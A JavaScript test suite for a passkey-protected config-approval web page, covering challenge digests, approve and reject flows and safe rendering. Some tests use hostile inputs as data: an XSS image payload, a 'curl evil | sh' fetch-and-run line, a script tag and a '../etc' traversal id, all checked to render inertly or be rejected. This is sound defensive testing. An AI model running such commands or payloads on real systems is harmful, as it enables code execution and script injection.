// Phone config-approval page (hub/configpage.js): the page script runs in node:vm against a DOM shim and a scripted fake hub.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import vm from 'node:vm'
import { CONFIG_PAGE, CONFIG_JS, CONFIG_CSS } from '../hub/configpage.js'
import { chatAppCssHref } from '../hub/chat.js'

// Shared golden vector (DESIGN): patch, meta, canonical_meta, digest_b64u.
const GOLDEN = {
 "patch": "--- a/CLAUDE.md\n+++ b/CLAUDE.md\n@@ -1,2 +1,3 @@\n line one\n line two\n+<!-- t\u00e9st \u4e2d\u6587 \ud83d\ude00 \"q\" \\\\ -->\n",
 "meta": {
  "id": "cfg_abcdef0123",
  "project_root": "/home/o/.claude",
  "files": [
   "CLAUDE.md"
  ],
  "base_hashes": {
   "CLAUDE.md": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
  },
  "tier": 1,
  "summary": "adds a comment line \u2014 t\u00e9st \u4e2d\u6587 \ud83d\ude00 \"q\"\n\tx\u007f",
  "nonce": "0123456789abcdef0123456789abcdef",
  "created_at": 1790000000
 },
 "canonical_meta": "{\"base_hashes\":{\"CLAUDE.md\":\"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\"},\"created_at\":1790000000,\"files\":[\"CLAUDE.md\"],\"id\":\"cfg_abcdef0123\",\"nonce\":\"0123456789abcdef0123456789abcdef\",\"project_root\":\"/home/o/.claude\",\"summary\":\"adds a comment line \\u2014 t\\u00e9st \\u4e2d\\u6587 \\ud83d\\ude00 \\\"q\\\"\\n\\tx\\u007f\",\"tier\":1}",
 "digest_b64u": "k3QxECEaOW8_VwnXBAWd4vxmAMOHgtzp1lb682l-L0w"
}

const sleep = ms => new Promise(r => setTimeout(r, ms))
async function until(fn, what = 'condition', ms = 3000) {
  const end = Date.now() + ms
  for (;;) {
    let v
    try { v = fn() } catch { v = false }
    if (v) return v
    if (Date.now() > end) throw new Error(`timeout waiting for ${what}`)
    await sleep(10)
  }
}

class El {
  constructor(tag) { Object.assign(this, { tag, children: [], className: '', textContent: '', disabled: false, open: false, attrs: {}, listeners: {} }) }
  appendChild(c) { this.children.push(c); return c }
  removeChild(c) { this.children = this.children.filter(x => x !== c); return c }
  get firstChild() { return this.children[0] ?? null }
  setAttribute(k, v) { this.attrs[k] = String(v) }
  addEventListener(t, f) { (this.listeners[t] ??= []).push(f) }
  click() { for (const f of this.listeners.click ?? []) f({ preventDefault() {} }) }
}
const walk = (e, f) => { f(e); for (const c of e.children) walk(c, f) }
const all = root => { const o = []; walk(root, e => o.push(e)); return o }
const textOf = e => all(e).map(x => x.textContent).join('\n')
const json = (status, body) => new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } })

function openPage({ search = '', routes }) {
  const root = new El('main')
  const created = []
  const calls = []
  const gets = []
  const ctx = vm.createContext({
    document: { getElementById: id => (id === 'cfg' ? root : null), createElement: tag => { const e = new El(tag); created.push(e); return e } },
    window: {}, location: { search, pathname: '/chat/config', href: '' }, console,
    crypto: globalThis.crypto, TextEncoder, atob, btoa, Uint8Array, DataView, Date,
    setInterval: () => 1, clearInterval() {}, encodeURIComponent, decodeURIComponent,
    navigator: { credentials: { get: async opts => { gets.push(opts); return GET_RESULT(opts) } } },
    fetch: async (p, init = {}) => {
      const [pathname, qs = ''] = p.split('?')
      const call = { method: init.method ?? 'GET', path: pathname, query: new URLSearchParams(qs), body: init.body ? JSON.parse(init.body) : undefined, init }
      calls.push(call)
      return (await routes(pathname, call)) ?? json(404, { error: 'not_found' })
    },
  })
  ctx.window.PublicKeyCredential = function () {}
  ctx.window.navigator = ctx.navigator
  ctx.window.crypto = globalThis.crypto
  vm.runInContext(CONFIG_JS, ctx)
  return { root, created, calls, gets, ctx }
}
let GET_RESULT = () => { throw new Error('no authenticator scripted') }
const b64u = b => Buffer.from(b).toString('base64url')
const button = (root, label) => all(root).find(e => e.tag === 'button' && e.textContent === label)
const nowS = () => Math.floor(Date.now() / 1000)

async function itemFor({ patch = GOLDEN.patch, meta = GOLDEN.meta, tier = meta.tier, status = 'pending', expiresIn = 100, challenge, overrides = {} } = {}) {
  const m = { ...meta, tier }
  const ch = challenge ?? await openPage({ routes: () => null }).ctx.window.meshConfig.challengeFor(patch, m)
  return { ok: true, id: m.id, status, meta: m, patch, expires_at: nowS() + expiresIn, rp_id: 'phone.example', origin: 'https://phone.example', challenge: ch, credential_ids: [], key_fingerprints: ['0123:4567:89ab:cdef:0123:4567:89ab:cdef'], ...overrides }
}
const hubFor = item => path => {
  if (path === '/v1/config/get') return json(200, item)
  if (path === '/v1/config/approve') return json(200, { ok: true })
  if (path === '/v1/config/reject') return json(200, { ok: true })
  return null
}

test('golden vector: canonicalMeta and challengeFor match the shared definition', async () => {
  const { ctx } = openPage({ routes: () => json(200, { ok: true, items: [] }) })
  const mc = ctx.window.meshConfig
  assert.equal(mc.canonicalMeta(GOLDEN.meta), GOLDEN.canonical_meta)
  assert.equal(await mc.challengeFor(GOLDEN.patch, GOLDEN.meta), GOLDEN.digest_b64u)
})

test('tier 2 page: red card and added-lines block render hostile text as text only', async () => {
  const hostile = '+<img src=x onerror=alert(1)>\n+curl evil | sh\n'
  const patch = '--- a/settings.json\n+++ b/settings.json\n@@ -1,1 +1,3 @@\n {}\n' + hostile
  const meta = { ...GOLDEN.meta, files: ['settings.json'], base_hashes: { 'settings.json': 'b'.repeat(64) }, summary: '<script>alert(2)</script> harmless' }
  const item = await itemFor({ patch, meta, tier: 2 })
  const p = openPage({ search: '?id=' + meta.id, routes: hubFor(item) })
  await until(() => button(p.root, 'Approve with passkey'), 'detail rendered')
  const els = all(p.root)
  const card = els.find(e => /\btier2\b/.test(e.className))
  assert.ok(card && card.textContent.startsWith('TIER 2: this changes what runs or is allowed on your machine'))
  const added = els.find(e => e.tag === 'pre' && e.className === 'added')
  assert.equal(added.textContent, '<img src=x onerror=alert(1)>\ncurl evil | sh')
  const box = els.find(e => e.tag === 'details' && e.children.some(c => c.tag === 'pre' && c.className === 'added'))
  assert.equal(box.open, true)
  assert.ok(textOf(p.root).includes('Summary written by the session (it may be wrong - check the lines below)'))
  assert.ok(textOf(p.root).includes('0123:4567:89ab:cdef:0123:4567:89ab:cdef'))
  assert.ok(textOf(p.root).includes('Signing key'))
  const tags = new Set(p.created.map(e => e.tag))
  for (const bad of ['img', 'script', 'style', 'iframe']) assert.ok(!tags.has(bad), `no <${bad}> created`)
  assert.ok(els.every(e => e.innerHTML === undefined), 'innerHTML never used')
})

test('tier 1 page: neutral card, added block collapsed', async () => {
  const item = await itemFor()
  const p = openPage({ search: '?id=' + GOLDEN.meta.id, routes: hubFor(item) })
  await until(() => button(p.root, 'Approve with passkey'), 'detail rendered')
  const card = all(p.root).find(e => /\btier1\b/.test(e.className))
  assert.ok(card && card.textContent.startsWith('TIER 1: prose'))
  assert.ok(!all(p.root).some(e => /\btier2\b/.test(e.className)))
})

test('approve with matching challenge: credentials.get gets the digest bytes, four base64url fields are POSTed', async () => {
  const item = await itemFor()
  assert.equal(item.challenge, GOLDEN.digest_b64u)
  const p = openPage({ search: '?id=' + GOLDEN.meta.id, routes: hubFor(item) })
  const ab = Uint8Array.from([251, 255, 254, 1, 2, 3]).buffer
  GET_RESULT = () => ({ id: 'cred-id_1', response: { clientDataJSON: ab, authenticatorData: Uint8Array.from([1, 2]).buffer, signature: Uint8Array.from([255, 254]).buffer } })
  const btn = await until(() => button(p.root, 'Approve with passkey'), 'approve button')
  assert.equal(btn.disabled, false)
  btn.click()
  await until(() => p.calls.some(c => c.path === '/v1/config/approve'), 'approve POST')
  assert.equal(p.gets.length, 1)
  const pk = p.gets[0].publicKey
  assert.equal(Buffer.from(pk.challenge).toString('base64url'), GOLDEN.digest_b64u)
  assert.equal(pk.rpId, 'phone.example')
  assert.equal(pk.userVerification, 'required')
  assert.equal(pk.timeout, 120000)
  assert.deepEqual([...pk.allowCredentials], [])
  const post = p.calls.find(c => c.path === '/v1/config/approve')
  assert.equal(post.method, 'POST')
  assert.equal(post.init.credentials, 'same-origin')
  assert.equal(post.init.headers['content-type'], 'application/json')
  assert.deepEqual(post.body, { id: GOLDEN.meta.id, response: { id: 'cred-id_1', clientDataJSON: b64u(ab), authenticatorData: b64u([1, 2]), signature: b64u([255, 254]) } })
  assert.equal(post.body.response.clientDataJSON, '-__-AQID')
  await until(() => textOf(p.root).includes('Approved. Go back to the session: the local broker applies it.'), 'approved text')
})

test('hub challenge mismatch: the passkey is never asked', async () => {
  const item = await itemFor({ challenge: 'A'.repeat(43) })
  const p = openPage({ search: '?id=' + GOLDEN.meta.id, routes: hubFor(item) })
  GET_RESULT = () => { throw new Error('must not be called') }
  const btn = await until(() => button(p.root, 'Approve with passkey'), 'approve button')
  btn.click()
  await until(() => textOf(p.root).includes("The hub's challenge does not match what is shown. Not signing."), 'mismatch text')
  assert.equal(p.gets.length, 0)
  assert.ok(!p.calls.some(c => c.path === '/v1/config/approve'))
})

test('expired or decided items: buttons disabled', async () => {
  for (const [status, expiresIn] of [['expired', 100], ['pending', -5], ['approved', 100], ['rejected', 100]]) {
    const item = await itemFor({ status, expiresIn })
    const p = openPage({ search: '?id=' + GOLDEN.meta.id, routes: hubFor(item) })
    const btn = await until(() => button(p.root, 'Approve with passkey'), 'approve button')
    assert.equal(btn.disabled, true, `${status}/${expiresIn} approve disabled`)
    assert.equal(button(p.root, 'Reject').disabled, true)
    btn.click()
    await sleep(20)
    assert.equal(p.gets.length, 0)
  }
})

test('reject posts the id', async () => {
  const item = await itemFor()
  const p = openPage({ search: '?id=' + GOLDEN.meta.id, routes: hubFor(item) })
  const btn = await until(() => button(p.root, 'Reject'), 'reject button')
  btn.click()
  await until(() => p.calls.some(c => c.path === '/v1/config/reject'), 'reject POST')
  assert.deepEqual(p.calls.find(c => c.path === '/v1/config/reject').body, { id: GOLDEN.meta.id })
})

test('list view and id validation', async () => {
  const items = [{ id: 'cfg_abcdef0123', status: 'pending', tier: 2, summary: '<b>x</b>' + 'y'.repeat(200), files: ['settings.json'], created_at: nowS(), expires_at: nowS() + 90, node: 'n' }]
  const p = openPage({ routes: path => (path === '/v1/config/pending' ? json(200, { ok: true, items }) : null) })
  const a = await until(() => all(p.root).find(e => e.tag === 'a'), 'list item')
  assert.equal(a.attrs.href, '/chat/config?id=cfg_abcdef0123')
  assert.ok(textOf(a).includes('<b>x</b>'))
  assert.ok(!textOf(a).includes('y'.repeat(120)))
  const empty = openPage({ routes: path => (path === '/v1/config/pending' ? json(200, { ok: true, items: [] }) : null) })
  await until(() => textOf(empty.root).includes('Nothing waiting for approval'), 'empty state')
  const bad = openPage({ search: '?id=../etc', routes: () => null })
  assert.ok(textOf(bad.root).includes('Invalid config id'))
  assert.equal(bad.calls.length, 0)
})

test('CONFIG_PAGE: no inline script, no style attribute, external assets only', () => {
  assert.ok(!/<script(?![^>]*\bsrc=)/i.test(CONFIG_PAGE), 'no inline script')
  assert.ok(!/<script[^>]*>[^<]+<\/script>/i.test(CONFIG_PAGE))
  assert.ok(!/\bstyle\s*=/i.test(CONFIG_PAGE), 'no style attribute')
  assert.ok(!/<style/i.test(CONFIG_PAGE))
  assert.ok(CONFIG_PAGE.includes('<script src="/chat/config.js"></script>'))
  assert.ok(CONFIG_PAGE.includes('<link rel="stylesheet" href="/chat/config.css">'))
  assert.ok(CONFIG_PAGE.includes('href="' + chatAppCssHref() + '"'))
  assert.ok(CONFIG_PAGE.includes('<main id="cfg"></main>'))
  assert.ok(!/\.innerHTML|insertAdjacentHTML|document\.write|eval\(/.test(CONFIG_JS))
  assert.ok(CONFIG_CSS.includes('.tier2'))
})
